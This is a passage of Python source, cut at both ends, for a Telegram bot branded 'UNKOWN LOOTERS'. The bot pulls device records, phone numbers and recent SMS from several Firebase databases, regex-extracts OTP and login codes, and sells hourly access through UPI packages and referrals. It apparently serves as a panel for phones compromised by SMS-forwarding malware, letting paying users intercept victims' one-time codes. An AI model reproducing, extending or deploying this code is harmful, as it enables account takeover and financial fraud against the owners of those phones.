                "phoneNumber", "mobile", "mobNo", "src", "originator",
                "senderNumber", "fromNumber"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in ("time", "timestamp", "date", "receivedTime", "received_at",
                    "sentTime", "dateTime", "createdAt"):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")
    
    # Universal TEST code detection conditions
    patterns = [
        r'\b(?:OTP|code|verification|verify|login|passcode)\D{0,20}(\d{4,8})\b',
        r'\b(\d{4,8})\b(?:\D{0,20})(?:OTP|code|verification|verify|login)\b',
    ]
    
    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            try:
                candidate = match.group(1)
                if candidate and candidate.isdigit() and 4 <= len(candidate) <= 8:
                    return candidate
            except:
                pass
    
    return None


def _otp_short_message(sender: str, body: str) -> str:
    parts = [part for part in re.split(r"[-_\s]+", str(sender)) if part]
    brand = "SMS"
    for part in parts:
        p = part.strip()
        if len(p) >= 3 and p.upper() not in ("S", "VM", "MSG", "SMS"):
            brand = p
            break
    return f"{brand.title()} login code received."


def _extract_number(sender: str) -> str:
    if not sender:
        return ""
    digits = re.sub(r'\D', '', sender)
    if len(digits) >= 10:
        return digits[-10:]
    return ""


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict):
            return None
        counts = Counter()
        for m in _newest_messages(msgs, limit=15):
            if not isinstance(m, dict):
                continue
            text = _extract_msg_body(m)
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = re.sub(r'\D', '', num)
                    if len(d) == 10 and d[0] in '6789':
                        counts[d] += 1
                    elif len(d) == 12 and d.startswith('91') and d[2] in '6789':
                        counts[d[2:]] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


# ============================================================
# FIREBASE FETCH
# ============================================================
async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif isinstance(data.get("devices"), dict):
            clients = data["devices"]
        messages = data.get("messages") if isinstance(data.get("messages"), dict) else {}
        if isinstance(clients, dict) and clients:
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(session, build_fb_endpoint(fb_url, "clients"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
        fb_get_json(session, build_fb_endpoint(fb_url, "devices"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
    )
    if cst == "SUCCESS" and isinstance(cdata, dict) and cdata:
        return cdata, {}
    if dst == "SUCCESS" and isinstance(ddata, dict) and ddata:
        return ddata, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(fb_url, f"messages/{cid}",
                                 query='orderBy="$key"&limitToLast=15')
        fetched, status, _ = await fb_get_json(
            session, murl, max_bytes=FB_CLIENTS_MAX_BYTES,
            timeout=min(FB_REQUEST_TIMEOUT, 4), retries=0)
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


async def fetch_devices_from_one(fb_url: str, fb_tag: str,
                                 only_online: bool = True,
                                 prefetched=None) -> Dict[str, dict]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    result = {}
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return {}
        phone_lookups = {}
        lookup_ids = [
            str(cid) for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or info.get("status") is True)
            and not _get_mob_no(info)
            and not isinstance(messages_node.get(cid), dict)
        ][:50]
        if lookup_ids:
            lookup_results = await asyncio.gather(*[
                _fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids
            ], return_exceptions=True)
            phone_lookups = {
                cid: phone for result in lookup_results
                if isinstance(result, tuple)
                for cid, phone in [result]
                if phone
            }
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue
                phone = _get_mob_no(info)
                if not phone:
                    m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
                    if not isinstance(m_data, dict):
                        try:
                            ext = phone_lookups.get(str(cid))
                            if ext:
                                phone = ext
                        except Exception:
                            pass
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext:
                            phone = ext
                if not phone:
                    continue
                prefixed_id = f"{fb_tag}|{cid}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid),
                    "phone": phone,
                    "raw": info,
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid,
                }
            except Exception:
                continue
        return result
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_from_one(fb_url: str, fb_tag: str, prefetched=None) -> Tuple[int, int]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    online = 0
    offline = 0
    try:
        clients, _ = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if is_online:
                    online += 1
                else:
                    offline += 1
            except Exception:
                continue
        return online, offline
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_all_firebases(fb_list: List[tuple], prefetched=None) -> Tuple[int, int, Dict[str, dict]]:
    prefetched = prefetched or {}
    tasks = [fetch_counts_from_one(url, tag, prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = 0
    total_offline = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0}
            continue
        per_fb[tag] = {"online": r[0], "offline": r[1]}
        total_online += r[0]
        total_offline += r[1]
    return total_online, total_offline, per_fb


async def fetch_devices_all_firebases(fb_list: List[tuple],
                                       only_online: bool = True,
                                       max_per_fb: int = 100,
                                       prefetched=None) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [fetch_devices_from_one(url, tag, only_online,
                                     prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "per_fb": {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices_task = fetch_devices_all_firebases(
            global_fb_list, only_online=True, max_per_fb=150)
        counts_task = fetch_counts_all_firebases(global_fb_list)
        devices, (online_count, offline_count, per_fb) = await asyncio.gather(
            devices_task, counts_task)
        global_device_cache = {
            "devices": devices or {},
            "online_count": len(devices or {}),
            "raw_online_count": online_count,
            "offline_count": offline_count,
            "per_fb": per_fb or {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("global device cache refresh failed: %s", exc)
    return global_device_cache


async def _global_device_refresh_loop():
    global _last_refresh_time
    while True:
        try:
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("global device refresh loop: %s", exc)
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)


async def fetch_last_sms(fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT):
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        url = build_fb_endpoint(fb_url, f"messages/{device_id}",
                                query=f'orderBy="$key"&limitToLast={limit}')
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        try:
            await session.close()
        except Exception:
            pass


# ============================================================
# SESSION STORE
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
admin_panel_live_tasks: Dict[int, asyncio.Task] = {}
bot_instance: Optional[Bot] = None
BOT_USERNAME: str = "Otp_random_bot"


# ============================================================
# FORCE JOIN HELPERS
# ============================================================
def _is_member_status(status: str) -> bool:
    # Private channel join-request: user is NOT member until admin approves.
    # Only true membership counts (request pending = left / not member).
    s = str(status or "").lower()
    return s in {"member", "administrator", "creator"}


async def _channel_access_ok(bot, channel: dict, user_id: int) -> bool:
    """True if member OR has pending join-request (approve not required)."""
    cid = str(channel.get("id") or "")
    if has_join_request(cid, user_id):
        return True
    try:
        member = await bot.get_chat_member(chat_id=channel["id"], user_id=user_id)
        if _is_member_status(member.status):
            return True
    except Exception as exc:
        logger.warning("membership check fail channel=%s uid=%s: %s", cid, user_id, exc)
    return False


async def get_unjoined_channels(bot, user_id: int) -> List[dict]:
    unjoined = []
    if user_id in ADMIN_IDS:
        return unjoined
    for channel in REQUIRED_CHANNELS:
        if not await _channel_access_ok(bot, channel, user_id):
            unjoined.append(channel)
    return unjoined


async def check_force_join(bot, user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    if not REQUIRED_CHANNELS:
        return True
    for channel in REQUIRED_CHANNELS:
        if not await _channel_access_ok(bot, channel, user_id):
            return False
    return True


async def _check_required_channels(bot, uid: int):
    missing = []
    for channel in REQUIRED_CHANNELS:
        ok = await _channel_access_ok(bot, channel, uid)
        if not ok:
            missing.append(channel.get("label") or channel.get("id"))
    return not missing, missing


def build_dynamic_force_join_keyboard(unjoined_channels: List[dict]) -> InlineKeyboardMarkup:
    rows: List[List[InlineKeyboardButton]] = []
    styles = ["danger", "primary", "danger", "primary"]
    for i, c in enumerate(unjoined_channels):
        style = styles[i % len(styles)]
        try:
            btn = InlineKeyboardButton(
                text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}",
                url=c["url"],
                api_kwargs={"style": style}
            )
        except TypeError:
            btn = InlineKeyboardButton(
                text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}", url=c["url"])
        rows.append([btn])
    try:
        check_btn = InlineKeyboardButton(
            text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣",
            callback_data="force_verify",
            api_kwargs={"style": "success"})
    except TypeError:
        check_btn = InlineKeyboardButton(
            text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣", callback_data="force_verify")
    rows.append([check_btn])
    return InlineKeyboardMarkup(rows)


def _force_join_kb():
    rows = []
    for channel in REQUIRED_CHANNELS:
        if channel.get("url"):
            try:
                rows.append([InlineKeyboardButton(
                    f"𝗝𝗢𝗜𝗡 {channel['label']}",
                    url=channel["url"],
                    api_kwargs={
                        "style": "primary",
                        "icon_custom_emoji_id": pe_id("plane"),
                    })])
            except TypeError:
                try:
                    rows.append([InlineKeyboardButton(
                        f"𝗝𝗢𝗜𝗡 {channel['label']}",
                        url=channel["url"],
                        icon_custom_emoji_id=pe_id("plane"))])
                except TypeError:
                    rows.append([InlineKeyboardButton(
                        f"𝗝𝗢𝗜𝗡 {channel['label']}", url=channel["url"])])
    rows.append([styled_button("𝗩𝗘𝗥𝗜𝗙𝗬 𝗝𝗢𝗜𝗡", "force_verify", "success", icon="check")])
    return InlineKeyboardMarkup(rows)


def build_forcejoin_caption(first_name: str = "User") -> str:
    safe = html_escape((first_name or "User").strip())
    return (
        f"{pe('crown')} <b>UNKOWN LOOTERS</b> {pe('shield')}\n\n"
        f"{pe('lock')} <b>CHANNEL JOIN REQUIRED</b>\n\n"
        f"{pe('party')} Hi <b>{safe}</b>!\n\n"
        f"{pe('plane')} Join all channels (public / private).\n"
        f"{pe('pin')} Private: join request bhej do (approve zaroori nahi).\n\n"
        f"{pe('check')} <b>CHECK MEMBERSHIP</b>"
    )


def build_welcome_caption_joined(first_name: str, user_id: int) -> str:
    safe_name = html_escape((first_name or "User").strip())
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"

    if user_id in ADMIN_IDS:
        remaining = "Unlimited ♾️"
    else:
        remaining = format_remaining_time(user_id)

    rec = _ensure_user_record(user_id)
    ref_count = rec.get("referral_count", 0)

    return (
        f"{pe('crown')} <b>UNKOWN LOOTERS</b> {pe('diamond')}\n\n"
        f"{pe('party')} Hii <b>{safe_name}</b> {pe('zap')}\n\n"
        f"{pe('rocket')} Welcome to UNKOWN LOOTERS\n\n"
        f"{pe('hourglass')} <b>ACCESS :</b> <code>{html_escape(str(remaining))}</code>\n\n"
        f"{pe('announce')} <b>YOUR REFERRAL LINK :</b>\n<code>{refer_link}</code>\n\n"
        f"{pe('chart')} <b>TOTAL REFERRALS :</b> <code>{ref_count}</code>\n\n"
        f"{referral_hours_text()}\n"
        f"{pe('gift')} <b>JOIN BONUS :</b> {_bold_num(get_joining_bonus_hours())} HOURS\n\n"
        f"{pe('down')} Tap below to start"
    )


# ============================================================
# CAPTCHA
# ============================================================
def _new_math_captcha():
    a = random.randint(2, 20)
    b = random.randint(2, 20)
    op = random.choice(("+", "-", "×"))
    answer = a + b if op == "+" else a - b if op == "-" else a * b
    return f"{a} {op} {b}", answer


# ============================================================
# SEND WELCOME
# ============================================================
async def send_welcome_photo(chat_id: int, first_name: str, *,
                              user_id: int = 0,
                              show_force_join: bool,
                              reply_markup=None, bot=None):
    """Send welcome: video → photo → text."""
    try:
        if show_force_join:
            caption = build_forcejoin_caption(first_name)
        else:
            caption = build_welcome_caption_joined(first_name, user_id)
        caption_html = _bold_blockquote(caption)

        if bot is not None:
            # 1) Video
            try:
                await bot.send_video(
                    chat_id=chat_id,
                    video=WELCOME_VIDEO_URL,
                    caption=caption_html,
                    parse_mode="HTML",
                    reply_markup=reply_markup,
                    supports_streaming=True,
                )
                return
            except Exception as e:
                logger.warning("[WELCOME] send_video failed: %s", e)
            # 2) Photo
            try:
                await bot.send_photo(
                    chat_id=chat_id,
                    photo=WELCOME_IMAGE_URL,
                    caption=caption_html,
                    parse_mode="HTML",
                    reply_markup=reply_markup,
                )
                return
            except Exception as e:
                logger.warning("[WELCOME] send_photo failed: %s", e)
            # 3) Text
            await bot.send_message(
                chat_id=chat_id, text=caption_html,
                parse_mode="HTML", reply_markup=reply_markup,
                disable_web_page_preview=True)
            return

        # HTTP fallback without bot instance
        base = f"https://api.telegram.org/bot{BOT_TOKEN}"
        async with aiohttp.ClientSession() as session:
            try:
                payload = {
                    "chat_id": chat_id,
                    "video": WELCOME_VIDEO_URL,
                    "caption": caption_html,
                    "parse_mode": "HTML",
                    "supports_streaming": True,
                }
                if reply_markup is not None:
                    payload["reply_markup"] = (
                        reply_markup.to_dict() if hasattr(reply_markup, "to_dict") else reply_markup
                    )
                async with session.post(
                    f"{base}/sendVideo", json=payload,
                    timeout=aiohttp.ClientTimeout(total=30),
                ) as resp:
                    data = await resp.json()
                    if data.get("ok"):
                        return
            except Exception as e:
                logger.warning("[WELCOME] http video failed: %s", e)
            try:
                payload = {
                    "chat_id": chat_id,
                    "photo": WELCOME_IMAGE_URL,
                    "caption": caption_html,
                    "parse_mode": "HTML",
                }
                if reply_markup is not None:
                    payload["reply_markup"] = (
                        reply_markup.to_dict() if hasattr(reply_markup, "to_dict") else reply_markup
                    )
                async with session.post(
                    f"{base}/sendPhoto", json=payload,
                    timeout=aiohttp.ClientTimeout(total=15),
                ) as resp:
                    data = await resp.json()
                    if data.get("ok"):
                        return
            except Exception as e:
                logger.warning("[WELCOME] http photo failed: %s", e)
    except Exception as e:
        logger.error(f"[WELCOME] error: {e}")


# ============================================================
# ACCESS MIDDLEWARE
# ============================================================
async def _require_access(update: Update, context: ContextTypes.DEFAULT_TYPE,
                          *, edit_target=None):
    user = update.effective_user
    uid = user.id

    # 1) Maintenance
    if maintenance_mode and uid not in ADMIN_IDS:
        maintenance_text = _bold_blockquote(
            f"{pe('warn')} BOT MAINTENANCE MODE ON {pe('zap')}")
        if edit_target is not None and update.callback_query:
            try:
                cq = update.callback_query
                if getattr(cq.message, "photo", None):
                    await cq.edit_message_caption(
                        caption=maintenance_text, parse_mode="HTML")
                else:
                    await cq.edit_message_text(
                        maintenance_text, parse_mode="HTML")
            except Exception:
                pass
        elif update.effective_message:
            try:
                await update.effective_message.reply_text(
                    maintenance_text, parse_mode="HTML")
            except Exception:
                pass
        return False

    # 2) Force Join
    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        joined = await check_force_join(context.bot, uid)
        user_access_state[uid] = joined
        if not joined:
            verified_access_users.discard(uid)
            context.user_data.pop("force_join_captcha", None)
            context.user_data.pop("force_join_verified", None)
            unjoined = await get_unjoined_channels(context.bot, uid)
            kb = build_dynamic_force_join_keyboard(unjoined)
            caption = build_forcejoin_caption(user.first_name or "User")
            if edit_target is not None and update.callback_query:
                try:
                    await update.callback_query.edit_message_caption(
                        caption=_bold_blockquote(caption),
                        parse_mode="HTML", reply_markup=kb)
                    return False
                except Exception:
                    pass
            chat_id = (update.effective_chat.id if update.effective_chat
                       else update.callback_query.message.chat_id)
            await send_welcome_photo(
                chat_id=chat_id, first_name=user.first_name or "User",
                user_id=uid, show_force_join=True,
                reply_markup=kb, bot=context.bot)
            return False

        # 3) Captcha
        if (captcha_enabled and uid not in ADMIN_IDS
                and uid not in verified_access_users
                and not context.user_data.get("force_join_verified")):
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            captcha_text = _bold_blockquote(
                f"{pe('lock')} VERIFY CAPTCHA\n\n"
                f"{pe('search')} Solve: {question} = ?")
            if edit_target is not None and update.callback_query:
                try:
                    cq = update.callback_query
                    if getattr(cq.message, "photo", None):
                        await cq.edit_message_caption(
                            caption=captcha_text, parse_mode="HTML")
                    else:
                        await cq.edit_message_text(
                            captcha_text, parse_mode="HTML")
                    return False
                except Exception:
                    pass
            chat_id = (update.effective_chat.id if update.effective_chat
                       else update.callback_query.message.chat_id)
            await context.bot.send_message(
                chat_id=chat_id, text=captcha_text, parse_mode="HTML")
            return False

    # 4) Access Time Check
    if uid not in ADMIN_IDS and not has_access(uid):
        access_msg = _bold_blockquote(
            f"{pe('warn')} ACCESS RESTRICTED\n\n"
            f"{pe('lock')} Your access has expired.\n\n"
            f"{referral_hours_text()}\n"
            f"{pe('diamond')} OR BUY A PACKAGE BELOW\n\n"
            f"{pe('announce')} YOUR REFERRAL LINK :\n"
            f"<code>https://t.me/{BOT_USERNAME}?start=ref_{uid}</code>\n\n"
            f"{pe('pin')} Share link or BUY to get access!")
        kb = access_expired_kb(uid)
        if edit_target is not None and update.callback_query:
            try:
                cq = update.callback_query
                if getattr(cq.message, "photo", None):
                    await cq.edit_message_caption(
                        caption=access_msg, parse_mode="HTML", reply_markup=kb)
                else:
                    await cq.edit_message_text(
                        access_msg, parse_mode="HTML", reply_markup=kb)
                return False
            except Exception:
                pass
        if update.effective_message:
            try:
                await update.effective_message.reply_text(
                    access_msg, parse_mode="HTML", reply_markup=kb)
            except Exception:
                pass
        return False

    return True


# ============================================================
# FORCE VERIFY CALLBACK
# ============================================================
async def force_verify_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    first_name = q.from_user.first_name or "User"

    if maintenance_mode and uid not in ADMIN_IDS:
        try:
            await q.edit_message_caption(
                caption=_bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡"),
                parse_mode="HTML")
        except Exception:
            pass
        return

    joined = await check_force_join(context.bot, uid)
    user_access_state[uid] = joined

    if joined:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        context.user_data.pop("force_join_verified", None)
        try:
            await q.answer("✅ All channels joined!")
        except Exception:
            pass
        try:
            await q.message.delete()
        except Exception:
            pass
        if captcha_enabled and uid not in ADMIN_IDS:
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            await context.bot.send_message(
                chat_id=q.message.chat_id,
                text=_bold_blockquote(
                    f"🔐 𝗩𝗘𝗥𝗜𝗙𝗬 𝗖𝗔𝗣𝗧𝗖𝗛𝗔\n\n"
                    f"🧮 Solve: {question} = ?"),
                parse_mode="HTML")
        else:
            await _send_main_menu(context, q.message.chat_id, first_name, uid)
    else:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        unjoined = await get_unjoined_channels(context.bot, uid)
        try:
            await q.answer("❌ Join all channels first!", show_alert=True)
        except Exception:
            pass
        kb = build_dynamic_force_join_keyboard(unjoined)
        try:
            await q.message.delete()
        except Exception:
            pass
        await send_welcome_photo(
            chat_id=q.message.chat_id, first_name=first_name,
            user_id=uid, show_force_join=True,
            reply_markup=kb, bot=context.bot)


# ============================================================
# MAIN MENU
# ============================================================
def connect_inline_kb():
    return InlineKeyboardMarkup([
        [styled_button("𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗡𝗨𝗠𝗕𝗘𝗥", "generate_number", "success", icon="zap")],
    ])


def access_expired_kb(user_id: int) -> InlineKeyboardMarkup:
    refer_url = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"
    share_url = (
        "https://t.me/share/url?url="
        + refer_url
        + "&text=Join%20this%20OTP%20Bot%20and%20get%20access!"
    )
    refer_btn = InlineKeyboardButton("𝗥𝗘𝗙𝗘𝗥 𝗙𝗥𝗜𝗘𝗡𝗗𝗦", url=share_url)
    try:
        refer_btn = InlineKeyboardButton(
            "𝗥𝗘𝗙𝗘𝗥 𝗙𝗥𝗜𝗘𝗡𝗗𝗦", url=share_url,
            api_kwargs={"icon_custom_emoji_id": pe_id("gift")})
    except TypeError:
        try:
            refer_btn = InlineKeyboardButton(
                "𝗥𝗘𝗙𝗘𝗥 𝗙𝗥𝗜𝗘𝗡𝗗𝗦", url=share_url,
                icon_custom_emoji_id=pe_id("gift"))
        except TypeError:
            pass
    return InlineKeyboardMarkup([
        [
            styled_button("𝗕𝗨𝗬 𝗔𝗖𝗖𝗘𝗦𝗦", "buy_packages", "success", icon="diamond"),
            refer_btn,
        ],
    ])


def buy_packages_kb() -> InlineKeyboardMarkup:
    rows = []
    active = [p for p in BUY_PACKAGES if p.get("active", True)]
    if not active:
        rows.append([styled_button("𝗡𝗢 𝗣𝗔𝗖𝗞𝗔𝗚𝗘𝗦", "noop_buy", "danger", icon="warn")])
    else:
        for p in active:
            label = p.get("label") or f"₹{p['price']:g} — {p['hours']:g}h"
            rows.append([
                styled_button(
                    label,
                    f"buy_select:{p['id']}",
                    "success",
                    icon="gift",
                )
            ])
    rows.append([styled_button("𝗕𝗔𝗖𝗞", "buy_back", "danger", icon="back")])
    return InlineKeyboardMarkup(rows)


def buy_payment_kb(pkg_id: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [styled_button("𝗦𝗨𝗕𝗠𝗜𝗧 𝗣𝗥𝗢𝗢𝗙", f"buy_submit:{pkg_id}", "success", icon="mail")],
        [styled_button("𝗕𝗔𝗖𝗞 𝗧𝗢 𝗣𝗔𝗖𝗞𝗔𝗚𝗘𝗦", "buy_packages", "primary", icon="back")],
    ])


def payment_submitted_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(
            "💬 𝗖𝗢𝗡𝗧𝗔𝗖𝗧 𝗔𝗗𝗠𝗜𝗡",
            url=f"https://t.me/{CONTACT_ADMIN_USERNAME}",
        )],
    ])


def admin_packages_kb() -> InlineKeyboardMarkup:
    rows = []
    if not BUY_PACKAGES:
        rows.append([styled_button("NO PACKAGES YET", "noop_buy", "danger", icon="warn")])
    else:
        for p in BUY_PACKAGES:
            active = p.get("active", True)
            label = p.get("label") or f"₹{p['price']:g}/{p['hours']:g}h"
            rows.append([
                styled_button(
                    label,
                    f"admin_pkg_info:{p['id']}",
                    "primary",
                    icon="online" if active else "red",
                )
            ])
            rows.append([
                styled_button("EDIT", f"admin_pkg_edit:{p['id']}", "primary", icon="pin"),
                styled_button("REMOVE", f"admin_pkg_del:{p['id']}", "danger", icon="cross"),
            ])
    rows.append([styled_button("ADD PACKAGE", "admin_pkg_add", "success", icon="gift")])
    rows.append([styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")])
    return InlineKeyboardMarkup(rows)


def admin_upi_kb() -> InlineKeyboardMarkup:
    upi = (UPI_CONFIG.get("upi_id") or "").strip()
    rows = []
    if upi:
        rows.append([styled_button("CHANGE UPI", "admin_upi_set", "primary", icon="key")])
        rows.append([styled_button("REMOVE UPI", "admin_upi_remove", "danger", icon="cross")])
    else:
        rows.append([styled_button("SET UPI", "admin_upi_set", "success", icon="key")])
    rows.append([styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")])
    return InlineKeyboardMarkup(rows)


def admin_payment_action_kb(pay_id: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            styled_button("✅ APPROVE", f"admin_pay_approve:{pay_id}", "success"),
            styled_button("❌ REJECT", f"admin_pay_reject:{pay_id}", "danger"),
        ],
        [styled_button("🔙 ADMIN PANEL", "admin_back", "primary")],
    ])


async def _send_main_menu(context, chat_id: int, first_name: str, uid: int):
    # Show joining bonus notice if granted on this session
    try:
        bonus_notice = None
        if hasattr(context, "user_data") and context.user_data is not None:
            bonus_notice = context.user_data.pop("join_bonus_notice", None)
        if bonus_notice:
            await context.bot.send_message(
                chat_id=chat_id,
                text=_bold_blockquote(
                    "🎉 𝗝𝗢𝗜𝗡𝗜𝗡𝗚 𝗕𝗢𝗡𝗨𝗦\n\n"
                    f"⏳ +{_bold_num(bonus_notice)} 𝗛𝗢𝗨𝗥𝗦 𝗔𝗖𝗖𝗘𝗦𝗦 𝗔𝗗𝗗𝗘𝗗\n"
                    f"📊 𝗔𝗰𝗰𝗲𝘀𝘀: {format_remaining_time(uid)}"),
                parse_mode="HTML",
            )
    except Exception as exc:
        logger.info("join bonus notice in menu failed uid=%s: %s", uid, exc)

    kb = connect_inline_kb()
    caption_html = _bold_blockquote(build_welcome_caption_joined(first_name, uid))

    # Prefer user profile photo as intro media (DP + caption)
    user_photo_id = None
    try:
        photos = await context.bot.get_user_profile_photos(user_id=uid, limit=1)
        if photos and photos.total_count > 0 and photos.photos:
            # largest size in first photo
            user_photo_id = photos.photos[0][-1].file_id
    except Exception as exc:
        logger.info("profile photo fetch failed uid=%s: %s", uid, exc)

    if user_photo_id:
        try:
            await context.bot.send_photo(
                chat_id=chat_id,
                photo=user_photo_id,
                caption=caption_html,
                parse_mode="HTML",
                reply_markup=kb,
            )
            return
        except Exception as exc:
            logger.warning("send user dp failed: %s", exc)

    try:
        await context.bot.send_video(
            chat_id=chat_id,
            video=WELCOME_VIDEO_URL,
            caption=caption_html,
            parse_mode="HTML",
            reply_markup=kb,
            supports_streaming=True,
        )
    except Exception as exc:
        logger.warning("welcome video failed, trying photo: %s", exc)
        try:
            await context.bot.send_photo(
                chat_id=chat_id,
                photo=WELCOME_IMAGE_URL,
                caption=caption_html,
                parse_mode="HTML",
                reply_markup=kb,
            )
        except Exception as exc2:
            logger.warning("welcome image failed, text fallback: %s", exc2)
            await context.bot.send_message(
                chat_id=chat_id,
                text=caption_html,
                parse_mode="HTML",
                reply_markup=kb,
            )


# ============================================================
# STYLING HELPERS
# ============================================================
def make_blockquote(text: str) -> str:
    if not text:
        return text
    stripped = text.strip()
    if stripped.startswith("<blockquote>") or stripped.startswith(">"):
        return text
    return f"<blockquote>{text}</blockquote>"


def _bold_blockquote(text: str) -> str:
    if str(text).lstrip().startswith("<blockquote>"):
        return str(text)
    raw = str(text)

    def convert_plain(value: str) -> str:
        converted = []
        for char in value.replace("*", ""):
            code = ord(char)
            if "A" <= char <= "Z":
                converted.append(chr(0x1D5D4 + (code - ord("A"))))
            elif "a" <= char <= "z":
                converted.append(chr(0x1D5EE + (code - ord("a"))))
            elif "0" <= char <= "9":
                converted.append(chr(0x1D7EC + (code - ord("0"))))
            else:
                converted.append(char)
        return html_escape("".join(converted), quote=False)

    pieces = []
    cursor = 0
    # Preserve <code>, <b>, <i>, <tg-emoji> so premium emoji & formatting survive
    pattern = re.compile(
        r"(?P<html_code><code>(?P<html_inner>.*?)</code>)"
        r"|(?P<html_b><b>(?P<b_inner>.*?)</b>)"
        r"|(?P<html_i><i>(?P<i_inner>.*?)</i>)"
        r"|(?P<tg_emoji><tg-emoji\s+emoji-id=\"(?P<eid>[^\"]+)\">(?P<efb>.*?)</tg-emoji>)"
